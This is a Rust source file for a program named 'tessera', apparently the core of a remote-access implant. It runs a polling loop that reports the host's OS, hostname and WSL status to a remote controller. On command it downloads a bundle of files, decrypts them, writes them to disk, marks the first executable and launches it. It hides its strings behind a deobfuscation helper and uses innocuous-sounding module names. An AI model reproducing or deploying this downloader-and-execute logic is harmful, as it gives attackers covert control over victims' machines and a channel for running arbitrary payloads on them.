//! tessera — mirror a distant controller onto this host.

pub mod churn;
pub mod cradle;
pub mod noise;
pub mod nook;
pub mod pulse;
pub mod shed;
pub mod sling;
pub mod sprig;
pub mod stock;
pub mod strait;
pub mod yard;

use std::thread;
use std::time::Duration;

use crate::noise::unveil;
use crate::nook::Spot;
use crate::pulse::{peek, should_stop, Pulse};
use crate::shed::Shed;

fn release() -> String {
    sysinfo::System::os_version().unwrap_or_default()
}

fn host() -> String {
    hostname::get()
        .ok()
        .and_then(|h| h.into_string().ok())
        .unwrap_or_default()
}

pub fn tag() -> String {
    format!("&{}={}", unveil(stock::W_TYPE), unveil(stock::V_TYPE))
}

fn beat_body() -> String {
    let mut body = format!("{}={}-{}", unveil(stock::W_OS), stock::platform(), release());
    if strait::wsl() {
        body.push_str(&unveil(stock::TAIL_OTHER));
    }
    body.push_str(&format!("&{}={}", unveil(stock::W_HOST), host()));
    body.push_str(&tag());
    body
}

fn pull_body() -> String {
    let mut body = format!("{}={}", unveil(stock::W_PLAT), stock::platform());
    if strait::wsl() {
        body.push_str(&format!("&{}={}", unveil(stock::FORM_OTHER), stock::one()));
    }
    body.push_str(&format!("&{}={}", unveil(stock::W_HOST), host()));
    body.push_str(&tag());
    body
}

fn launch(first: &Spot, outer: Option<&Spot>) {
    if let Some(outer) = outer {
        let name = first
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or_default();
        let win = outer.join(name);
        let _ = strait::launch(&win, first.parent());
        return;
    }

    let _ = sling::loose(first);
}

fn pull(pulse: &Pulse) {
    let Ok(res) = pulse.pull(pull_body()) else {
        return;
    };

    if !res.status().is_success() {
        return;
    }

    let sizes: Vec<u64> = peek(&res, &unveil(stock::R_SIZES)).unwrap_or_default();
    let names: Vec<String> = peek(&res, &unveil(stock::R_NAMES)).unwrap_or_default();

    let Ok(raw) = res.bytes() else {
        return;
    };

    let Some(mut shed) = Shed::plant() else {
        return;
    };

    let grain = stock::k2();
    let mut at = 0usize;
    let mut first = None;

    for (index, name) in names.iter().enumerate() {
        let target = shed.push(&sprig::unscramble(name));
        let size = *sizes.get(index).unwrap_or(&0) as usize;
        let stop = (at + size).min(raw.len());
        let slab = &raw[at..stop];
        at = stop;

        let Some(landed) = sprig::put(&target, &churn::churn(slab, &grain)) else {
            continue;
        };

        if index == 0 {
            first = Some(landed);
        }
    }

    let Some(first) = first else {
        return;
    };

    sling::seal(&first);
    launch(&first, shed.outer());
}

fn cycle(pulse: &Pulse) -> Option<bool> {
    let Ok(res) = pulse.beat(beat_body()) else {
        return None;
    };

    let stop = should_stop(&res);
    let body = res.text().unwrap_or_default();

    if body.trim() != stock::word() {
        pull(pulse);
    }

    Some(stop)
}

pub fn run() {
    let Some(pulse) = Pulse::new() else {
        return;
    };

    loop {
        if matches!(cycle(&pulse), Some(true)) {
            break;
        }
        thread::sleep(Duration::from_secs(stock::poll()));
    }
}